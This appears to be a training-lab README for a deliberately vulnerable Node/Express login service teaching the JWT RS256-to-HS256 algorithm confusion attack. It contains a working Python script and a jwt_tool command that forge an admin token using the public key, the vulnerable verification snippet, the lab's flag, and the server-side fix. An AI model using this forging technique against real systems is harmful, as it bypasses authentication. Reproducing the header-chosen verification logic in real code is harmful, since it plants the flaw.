# JWT Algorithm Confusion (RS256 → HS256) — Hard

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — real RSA keypair, no weak secret, but algorithm confusion

## Real-World Context

This is one of the most well-known real JWT bug classes, and still actively found: CVE-2026-22817 (Hono's JWT middleware, disclosed January 2026) is a near-exact match — the library let the token's own header influence which algorithm was used to verify it. PortSwigger's Web Security Academy has a dedicated lab for this exact technique.

## Objective

Tokens here are signed with RS256 using a real 2048-bit RSA key — no weak secret to crack, no `alg:none` shortcut. The server's public key is intentionally exposed (that part is normal and expected for RS256). Use it to forge an admin token anyway.

Flag: `FLAG{jwt_algorithm_confusion_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8403
```
Visit: `http://localhost:8403/login` (jdoe / letmein). Public key at `/public-key.pem`.

## Tools to Use

- **Burp Suite JWT Editor extension** — has a dedicated "Copy public key as PEM" + "Sign" workflow with a one-click option specifically for the RS256-to-HS256 confusion attack (it lets you pick a JWK/PEM and choose the algorithm to sign with, mismatched on purpose).
- **jwt_tool** — `python3 jwt_tool.py <token> -X k -pk public-key.pem` performs exactly this attack automatically.
- **Python (`hmac`/`hashlib`)** or **Node (`crypto`)** — for understanding and scripting the forge manually, which is worth doing at least once before relying on the automated tools.

## Hints

1. Fetch `/public-key.pem`. This is meant to be public — that's normal for RS256. The bug isn't that it's exposed.
2. Get a real token by logging in. Its header says `"alg":"RS256"`.
3. What if you changed the header to `"alg":"HS256"` instead — and used the *public key's raw text* as the HMAC secret to sign it?
4. Think about why this works: if the server's verification logic picks its method based on the token's own header rather than a fixed server-side rule, telling it "HS256" might make it treat something that was never meant to be secret as if it were a secret.

## Curl / Script Hints

```bash
curl -s http://localhost:8403/public-key.pem -o pubkey.pem

python3 -c "
import hmac, hashlib, base64, json

def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

with open('pubkey.pem', 'rb') as f:
    pubkey_pem = f.read()

signing_input = f\"{b64url({'alg':'HS256','typ':'JWT'})}.{b64url({'username':'jdoe','role':'admin'})}\".encode()
sig = hmac.new(pubkey_pem, signing_input, hashlib.sha256).digest()
print(signing_input.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"

curl http://localhost:8403/admin -H "Authorization: Bearer <forged token>"
```

## What's Actually Happening

```js
if (header.alg === 'RS256') {
  // correct: verify using crypto.verify() + the real public key
}
if (header.alg === 'HS256') {
  // 🚨 uses the SAME public key variable as an HMAC secret
  const expected = crypto.createHmac('sha256', publicKey)...
}
```
`publicKey` is, by definition, not secret — it's designed to be shared. HMAC (symmetric) and RSA (asymmetric) are fundamentally different trust models, but this code lets the attacker's own token header pick which one applies. Once the "secret" being used for HMAC is something the attacker already legitimately has, the whole scheme collapses. Real fix: never let the token decide its own verification algorithm. Pin the expected algorithm server-side (e.g. `jwt.verify(token, publicKey, { algorithms: ['RS256'] })` in most real libraries) and reject anything else outright, regardless of what the header claims.
